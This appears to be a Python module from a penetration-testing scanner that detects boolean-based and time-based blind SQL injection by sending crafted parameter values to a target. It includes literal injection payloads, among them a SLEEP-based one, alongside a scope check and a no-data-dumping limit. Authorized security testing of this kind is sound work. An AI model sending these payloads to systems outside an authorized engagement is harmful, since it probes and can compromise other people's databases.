"""Blind SQL injection engine (Phase 4) — boolean + time-based.

Goes beyond error-based detection with differential analysis:
  * boolean-based: a TRUE condition matches the baseline response while a FALSE
    condition differs — confirmed by the differential, not a single response.
  * time-based: a SLEEP payload adds a measurable, repeatable delay over the
    baseline, above a threshold, accounting for ordinary latency.

Transport + clock are injectable, so it unit-tests deterministically without a
live DB. Proof ceiling: confirm the boolean/time differential — never dump data.
"""
from __future__ import annotations

import time as _time
from dataclasses import dataclass
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

from engines.evidence import HTTPRequest


def _set_param(url: str, name: str, value: str) -> str:
    parts = urlparse(url)
    q = dict(parse_qsl(parts.query))
    q[name] = value
    return urlunparse(parts._replace(query=urlencode(q)))


@dataclass
class BlindResult:
    confirmed: bool
    technique: str = ""        # boolean | time | ""
    param: str = ""
    detail: str = ""


class BlindSQLiEngine:
    slug = "sqli-blind"
    cwe = "CWE-89"

    # value suffixes appended to a seed value
    TRUE = "1' AND '1'='1"
    FALSE = "1' AND '1'='2"
    SLEEP = "1' AND SLEEP(5)-- -"
    BASE = "1"

    def __init__(self, engagement, transport, clock=_time.monotonic,
                 time_threshold: float = 4.0, repeats: int = 2):
        self.engagement = engagement
        self.transport = transport
        self.clock = clock
        self.threshold = time_threshold
        self.repeats = repeats

    def _send(self, url: str):
        t0 = self.clock()
        resp = self.transport.send(HTTPRequest("GET", url, {"User-Agent": "omnitrix-blindsqli/1.0"}))
        return self.clock() - t0, resp

    def _similar(self, a, b) -> bool:
        # cheap structural similarity: same status + close body length
        if a.status_code != b.status_code:
            return False
        la, lb = len(a.body or ""), len(b.body or "")
        return abs(la - lb) <= max(8, int(0.05 * max(la, lb, 1)))

    def test(self, base_url: str, param: str = "id") -> BlindResult:
        from core.scope import assert_in_scope
        assert_in_scope(self.engagement, base_url)

        # --- boolean-based: TRUE ~ baseline, FALSE differs ---
        _, r_base = self._send(_set_param(base_url, param, self.BASE))
        _, r_true = self._send(_set_param(base_url, param, self.TRUE))
        _, r_false = self._send(_set_param(base_url, param, self.FALSE))
        if self._similar(r_base, r_true) and not self._similar(r_true, r_false):
            return BlindResult(True, "boolean", param,
                               "TRUE condition matched baseline while FALSE diverged "
                               "(boolean-based blind SQLi).")

        # --- time-based: repeated SLEEP delay over baseline ---
        base_times = [self._send(_set_param(base_url, param, self.BASE))[0]
                      for _ in range(self.repeats)]
        sleep_times = [self._send(_set_param(base_url, param, self.SLEEP))[0]
                       for _ in range(self.repeats)]
        base_avg = sum(base_times) / len(base_times)
        sleep_avg = sum(sleep_times) / len(sleep_times)
        if sleep_avg - base_avg >= self.threshold and min(sleep_times) - base_avg >= self.threshold * 0.6:
            return BlindResult(True, "time", param,
                               f"SLEEP payload added {sleep_avg - base_avg:.1f}s over "
                               f"baseline across {self.repeats} trials (time-based blind SQLi).")

        return BlindResult(False, "", param, "no reliable boolean/time differential")
